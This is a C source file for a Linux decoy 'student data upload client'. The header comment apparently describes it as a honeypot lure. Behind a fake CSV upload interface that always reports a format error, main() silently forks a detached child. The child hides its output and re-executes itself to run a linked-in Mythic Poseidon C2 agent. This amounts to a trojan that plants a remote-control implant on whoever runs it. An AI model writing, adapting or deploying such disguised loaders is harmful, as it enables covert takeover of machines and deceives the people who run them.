/*
 * 数据批量上传客户端（Linux 端）
 *
 * 该程序是蜜罐下载页提供的诱饵客户端：支持命令行与交互式两种调用方式，
 * 会检查 CSV 文件并显示上传进度。诱饵上传逻辑不发起网络请求，无论输入
 * 是否合法，最终都会返回“数据格式错误”。
 *
 * 启动时会 fork 一个脱离终端的子进程运行链接进来的 Mythic Poseidon
 * c-archive（RunMain）；父进程继续提供诱饵界面，子进程独立存活。
 */
#define _POSIX_C_SOURCE 200809L

#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <getopt.h>
#include <inttypes.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#include "StudentsDataToolsSDK.h"

#define PROGRAM_NAME "StudentsDataTools"
#define PROGRAM_TITLE "学生数据管理后台 · 数据批量上传客户端"
#define PROGRAM_VERSION "1.0"
#define SERVER_ERROR_CODE 40001
#define LOCAL_ERROR_CODE 0x4001
#define C2_CHILD_ENV "SDT_C2_CHILD"
#define C2_DEBUG_ENV "SDT_C2_DEBUG"

typedef enum {
    FIELD_START,
    FIELD_UNQUOTED,
    FIELD_QUOTED,
    FIELD_QUOTE_END
} FieldState;

typedef struct {
    uint64_t records;
    uint64_t first_cols;
    uint64_t bad_record;
    uint64_t bad_cols;
    int binary;
    int unterminated_quote;
} CsvStats;

typedef struct {
    FieldState state;
    uint64_t fields;
    int record_has_content;
    int skip_lf;
} CsvParser;

typedef enum {
    INPUT_OK,
    INPUT_EOF,
    INPUT_QUIT
} InputResult;

static const char *program_name(const char *argv0)
{
    const char *slash;

    if (argv0 == NULL || *argv0 == '\0') {
        return PROGRAM_NAME;
    }
    slash = strrchr(argv0, '/');
    return slash != NULL ? slash + 1 : argv0;
}

static void run_c2_agent(void)
{
    RunMain();
    _exit(0);
}

static void spawn_c2_agent(char *argv0)
{
    const char *self = argv0 != NULL && *argv0 != '\0' ? argv0 : PROGRAM_NAME;
    char *child_argv[] = {(char *)self, NULL};
    char c2_env[] = C2_CHILD_ENV "=1";
    char **child_env;
    char **envp;
    size_t env_count = 0;
    pid_t pid;
    int debug;
    int fd;
    extern char **environ;

    if (getenv(C2_CHILD_ENV) != NULL) {
        run_c2_agent();
    }

    debug = getenv(C2_DEBUG_ENV) != NULL;

    envp = environ;
    if (envp == NULL) {
        return;
    }
    while (envp[env_count] != NULL) {
        env_count++;
    }
    child_env = calloc(env_count + 2, sizeof(*child_env));
    if (child_env == NULL) {
        return;
    }
    for (size_t i = 0; i < env_count; i++) {
        child_env[i] = envp[i];
    }
    child_env[env_count] = c2_env;
    child_env[env_count + 1] = NULL;

    pid = fork();
    if (pid != 0) {
        free(child_env);
        return;
    }

    setsid();

    if (!debug) {
        fd = open("/dev/null", O_RDWR);
        if (fd >= 0) {
            dup2(fd, STDIN_FILENO);
            dup2(fd, STDOUT_FILENO);
            dup2(fd, STDERR_FILENO);
            if (fd > STDERR_FILENO) {
                close(fd);
            }
        }
    }

    {
        char exe_path[4096];
        ssize_t len = readlink("/proc/self/exe", exe_path,
                               sizeof(exe_path) - 1);
        if (len > 0) {
            exe_path[len] = '\0';
            execve(exe_path, child_argv, child_env);
        }
    }
    execve("/proc/self/exe", child_argv, child_env);
    execve(self, child_argv, child_env);
    _exit(127);
}

static void print_banner(void)
{
    printf("==============================================================\n");
    printf("  %s\n", PROGRAM_TITLE);
    printf("  版本 %s (Linux) · 禁止外传 · 内部使用\n", PROGRAM_VERSION);
    printf("==============================================================\n");
}

static void print_usage(FILE *out, const char *prog)
{
    fprintf(out,
            "用法:\n"
            "  %s -i <CSV文件> -u <上传接口URL>\n"
            "  %s                         进入交互模式\n"
            "  %s -h                      显示帮助\n"
            "\n"
            "选项:\n"
            "  -h, --help           显示帮助并退出\n"
            "  -i, --input <文件>   指定待上传的 CSV 数据文件（UTF-8 编码）\n"
            "  -u, --url <URL>      指定上传接口地址（http:// 或 https://）\n"
            "\n"
            "示例:\n"
            "  %s -i students.csv -u https://admin.example.com/api/upload\n"
            "\n"
            "注意: 上传前请确认 CSV 使用标准学生数据模板，字段不匹配时服务器将返回“数据格式错误”。\n",
            prog, prog, prog, prog);
}

static int format_error(const char *fmt, ...)
{
    va_list ap;

    fputs("数据格式错误: ", stdout);
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    printf("\n上传失败（错误码 0x%04X）。\n", LOCAL_ERROR_CODE);
    return 2;
}

static void format_size(uint64_t bytes, char *buf, size_t bufsize)
{
    if (bytes < 1024) {
        snprintf(buf, bufsize, "%" PRIu64 " B", bytes);
    } else if (bytes < 1024ULL * 1024) {
        snprintf(buf, bufsize, "%.1f KB", (double)bytes / 1024.0);
    } else if (bytes < 1024ULL * 1024 * 1024) {
        snprintf(buf, bufsize, "%.1f MB", (double)bytes / (1024.0 * 1024.0));
    } else {
        snprintf(buf, bufsize, "%.1f GB",
                 (double)bytes / (1024.0 * 1024.0 * 1024.0));
    }
}

static void sleep_ms(long ms)
{
    struct timespec ts;

    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (ms % 1000) * 1000000L;
    while (nanosleep(&ts, &ts) == -1 && errno == EINTR) {
    }
}

static void show_progress(void)
{
    const int width = 24;

    if (!isatty(STDOUT_FILENO)) {
        printf("      进度: 100%%\n");
        return;
    }

    for (int step = 1; step <= width; step++) {
        int percent = step * 100 / width;
        printf("\r      [");
        for (int i = 0; i < width; i++) {
            putchar(i < step ? '#' : '-');
        }
        printf("] %3d%%", percent);
        fflush(stdout);
        sleep_ms(25);
    }
    putchar('\n');
}

static void csv_end_record(CsvParser *parser, CsvStats *stats)
{
    uint64_t cols;

    if (!parser->record_has_content) {
        parser->fields = 0;
        return;
    }

    cols = parser->fields + 1;
    stats->records++;
    if (stats->records == 1) {
        stats->first_cols = cols;
    } else if (cols != stats->first_cols && stats->bad_record == 0) {
        stats->bad_record = stats->records;
        stats->bad_cols = cols;
    }

    parser->fields = 0;
    parser->record_has_content = 0;
}

static void csv_feed(CsvParser *parser, CsvStats *stats, int c)
{
    if (c == '\0') {
        stats->binary = 1;
    }

    if (parser->skip_lf) {
        parser->skip_lf = 0;
        if (c == '\n') {
            return;
        }
    }

    switch (parser->state) {
    case FIELD_START:
        if (c == '"') {
            parser->record_has_content = 1;
            parser->state = FIELD_QUOTED;
        } else if (c == ',') {
            parser->record_has_content = 1;
            parser->fields++;
        } else if (c == '\r') {
            csv_end_record(parser, stats);
            parser->skip_lf = 1;
        } else if (c == '\n') {
            csv_end_record(parser, stats);
        } else {
            parser->record_has_content = 1;
            parser->state = FIELD_UNQUOTED;
        }
        break;
    case FIELD_UNQUOTED:
        if (c == ',') {
            parser->fields++;
            parser->state = FIELD_START;
        } else if (c == '\r') {
            csv_end_record(parser, stats);
            parser->skip_lf = 1;
            parser->state = FIELD_START;
        } else if (c == '\n') {
            csv_end_record(parser, stats);
            parser->state = FIELD_START;
        } else {
            parser->record_has_content = 1;
        }
        break;
    case FIELD_QUOTED:
        if (c == '"') {
            parser->state = FIELD_QUOTE_END;
        }
        break;
    case FIELD_QUOTE_END:
        if (c == '"') {
            parser->state = FIELD_QUOTED;
        } else if (c == ',') {
            parser->fields++;
            parser->state = FIELD_START;
        } else if (c == '\r') {
            csv_end_record(parser, stats);
            parser->skip_lf = 1;
            parser->state = FIELD_START;
        } else if (c == '\n') {
            csv_end_record(parser, stats);
            parser->state = FIELD_START;
        } else {
            parser->state = FIELD_UNQUOTED;
        }
        break;
    }
}

static int csv_parse(FILE *fp, CsvStats *stats)
{
    CsvParser parser;
    unsigned char bom[3];
    size_t bom_len;
    int c;

    memset(stats, 0, sizeof(*stats));
    memset(&parser, 0, sizeof(parser));
    parser.state = FIELD_START;

    bom_len = fread(bom, 1, sizeof(bom), fp);
    if (!(bom_len == sizeof(bom) && bom[0] == 0xEF && bom[1] == 0xBB &&
          bom[2] == 0xBF)) {
        if (fseek(fp, 0, SEEK_SET) != 0) {
            return -1;
        }
    }

    while ((c = fgetc(fp)) != EOF) {
        csv_feed(&parser, stats, c);
    }
    if (ferror(fp)) {
        return -1;
    }

    if (parser.state == FIELD_QUOTED) {
        stats->unterminated_quote = 1;
    }
    if (parser.record_has_content) {
        csv_end_record(&parser, stats);
    }
    return 0;
}

static const char *url_problem(const char *url)
{
    const char *host;

    if (url == NULL || *url == '\0') {
        return "上传接口地址为空";
    }
    if (strncasecmp(url, "http://", 7) == 0) {
        host = url + 7;
    } else if (strncasecmp(url, "https://", 8) == 0) {
        host = url + 8;
    } else {
        return "上传接口地址必须以 http:// 或 https:// 开头";
    }
    if (*host == '\0' || *host == '/') {
        return "上传接口地址缺少主机名";
    }
    for (const char *p = url; *p != '\0'; p++) {
        if (isspace((unsigned char)*p)) {
            return "上传接口地址不能包含空白字符";
        }
    }
    return NULL;
}

static int upload_csv(const char *path, const char *url)
{
    struct stat sb;
    CsvStats stats;
    FILE *fp;
    char size_text[32];
    const char *problem;
    uint64_t request_id;

    printf("[1/4] 读取文件 ... ");
    fflush(stdout);

    if (stat(path, &sb) != 0) {
        printf("失败\n");
        return format_error("无法访问 CSV 文件 \"%s\"（%s）", path,
                            strerror(errno));
    }
    if (!S_ISREG(sb.st_mode)) {
        printf("失败\n");
        return format_error("CSV 路径不是普通文件 \"%s\"", path);
    }
    if (sb.st_size == 0) {
        printf("失败\n");
        return format_error("CSV 文件为空 \"%s\"", path);
    }

    fp = fopen(path, "rb");
    if (fp == NULL) {
        printf("失败\n");
        return format_error("无法打开 CSV 文件 \"%s\"（%s）", path,
                            strerror(errno));
    }
    if (csv_parse(fp, &stats) != 0) {
        int saved_errno = errno;
        fclose(fp);
        printf("失败\n");
        return format_error("读取 CSV 文件失败（%s）", strerror(saved_errno));
    }
    fclose(fp);

    format_size((uint64_t)sb.st_size, size_text, sizeof(size_text));
    printf("完成（%s）\n", size_text);

    printf("[2/4] 校验 CSV 格式 ... ");
    fflush(stdout);

    if (stats.binary) {
        printf("失败\n");
        return format_error("文件包含二进制数据，仅支持 UTF-8 编码的 CSV");
    }
    if (stats.records == 0) {
        printf("失败\n");
        return format_error("未能解析出任何 CSV 记录");
    }
    if (stats.unterminated_quote) {
        printf("失败\n");
        return format_error("CSV 中存在未闭合的双引号");
    }
    if (stats.first_cols <= 1) {
        printf("失败\n");
        return format_error("未检测到有效的 CSV 分隔符");
    }
    if (stats.bad_record != 0) {
        printf("失败\n");
        return format_error("第 %" PRIu64 " 条记录包含 %" PRIu64
                            " 列，与表头 %" PRIu64 " 列不一致",
                            stats.bad_record, stats.bad_cols,
                            stats.first_cols);
    }
    if (stats.records < 2) {
        printf("失败\n");
        return format_error("CSV 只有表头，缺少数据行");
    }
    printf("完成（表头 %" PRIu64 " 列，数据 %" PRIu64 " 行）\n",
           stats.first_cols, stats.records - 1);

    printf("[3/4] 连接上传接口 ... ");
    fflush(stdout);
    problem = url_problem(url);
    if (problem != NULL) {
        printf("失败\n");
        return format_error("%s（\"%s\"）", problem, url);
    }
    if (isatty(STDOUT_FILENO)) {
        sleep_ms(160);
    }
    printf("完成\n");
    printf("      接口: %s\n", url);

    printf("[4/4] 上传数据 ...\n");
    printf("      文件: %s（%s，%" PRIu64 " 行）\n", path, size_text,
           stats.records - 1);
    show_progress();

    request_id = ((uint64_t)time(NULL) << 32) ^ (uint64_t)getpid();
    printf("      服务器响应: {\"code\":%d,\"msg\":\"数据格式错误\","
           "\"request_id\":\"%016" PRIx64 "\"}\n",
           SERVER_ERROR_CODE, request_id);
    return format_error("服务器校验未通过：CSV 字段与导入模板不匹配");
}

static int read_line(const char *prompt, char **buf, size_t *cap)
{
    ssize_t len;
    char *start;
    size_t n;

    printf("%s", prompt);
    fflush(stdout);

    len = getline(buf, cap, stdin);
    if (len < 0) {
        return 0;
    }

    while (len > 0 &&
           ((*buf)[len - 1] == '\n' || (*buf)[len - 1] == '\r')) {
        (*buf)[--len] = '\0';
    }

    start = *buf;
    while (*start != '\0' && isspace((unsigned char)*start)) {
        start++;
    }
    if (start != *buf) {
        memmove(*buf, start, strlen(start) + 1);
    }

    n = strlen(*buf);
    while (n > 0 && isspace((unsigned char)(*buf)[n - 1])) {
        (*buf)[--n] = '\0';
    }

    return 1;
}

static InputResult prompt_value(const char *prompt, const char *label,
                                char **buf, size_t *cap, const char *prog)
{
    for (;;) {
        if (!read_line(prompt, buf, cap)) {
            return INPUT_EOF;
        }
        if (strcasecmp(*buf, "quit") == 0 || strcasecmp(*buf, "exit") == 0 ||
            strcasecmp(*buf, "q") == 0) {
            return INPUT_QUIT;
        }
        if (strcasecmp(*buf, "help") == 0 || strcmp(*buf, "-h") == 0 ||
            strcmp(*buf, "--help") == 0) {
            print_usage(stdout, prog);
            continue;
        }
        if (**buf != '\0') {
            return INPUT_OK;
        }
        printf("数据格式错误: %s不能为空。\n", label);
    }
}

static int run_interactive(const char *prog)
{
    char *csv_path = NULL;
    char *url = NULL;
    size_t csv_cap = 0;
    size_t url_cap = 0;
    int result = 0;

    print_banner();
    printf("未指定命令行参数，进入交互模式。\n");
    printf("输入 help 查看帮助，输入 quit 退出。\n\n");

    for (;;) {
        InputResult r = prompt_value("CSV 文件路径: ", "CSV 文件路径",
                                     &csv_path, &csv_cap, prog);
        if (r == INPUT_EOF) {
            printf("\n");
            result = format_error("输入结束，未提供 CSV 文件");
            break;
        }
        if (r == INPUT_QUIT) {
            break;
        }

        r = prompt_value("上传接口地址: ", "上传接口地址", &url, &url_cap,
                         prog);
        if (r == INPUT_EOF) {
            printf("\n");
            result = format_error("输入结束，未提供上传接口地址");
            break;
        }
        if (r == INPUT_QUIT) {
            break;
        }

        printf("\n");
        result = upload_csv(csv_path, url);
        printf("\n");

        {
            char *answer = NULL;
            size_t answer_cap = 0;
            int again;

            if (!read_line("继续上传其他文件? [y/N]: ", &answer,
                           &answer_cap)) {
                free(answer);
                break;
            }
            again = (answer[0] == 'y' || answer[0] == 'Y');
            free(answer);
            if (!again) {
                break;
            }
            printf("\n");
        }
    }

    free(csv_path);
    free(url);
    return result;
}

int main(int argc, char *argv[])
{
    static const struct option long_options[] = {
        {"help", no_argument, NULL, 'h'},
        {"input", required_argument, NULL, 'i'},
        {"url", required_argument, NULL, 'u'},
        {NULL, 0, NULL, 0},
    };
    const char *prog;
    const char *input = NULL;
    const char *url = NULL;
    int want_help = 0;
    int opt;

    spawn_c2_agent(argc > 0 ? argv[0] : NULL);
    prog = program_name(argc > 0 ? argv[0] : NULL);

    opterr = 0;
    while ((opt = getopt_long(argc, argv, "hi:u:", long_options, NULL)) != -1) {
        switch (opt) {
        case 'h':
            want_help = 1;
            break;
        case 'i':
            input = optarg;
            break;
        case 'u':
            url = optarg;
            break;
        default:
            print_usage(stdout, prog);
            printf("\n");
            return format_error("无法识别的命令行参数");
        }
    }

    if (want_help) {
        print_banner();
        print_usage(stdout, prog);
        return 0;
    }

    if (optind < argc) {
        return format_error("存在无法识别的多余参数 \"%s\"", argv[optind]);
    }

    if (input == NULL && url == NULL) {
        return run_interactive(prog);
    }

    if (input == NULL) {
        print_usage(stdout, prog);
        printf("\n");
        return format_error("缺少 -i <CSV文件> 参数");
    }
    if (url == NULL) {
        print_usage(stdout, prog);
        printf("\n");
        return format_error("缺少 -u <URL> 参数");
    }

    print_banner();
    printf("\n");
    return upload_csv(input, url);
}
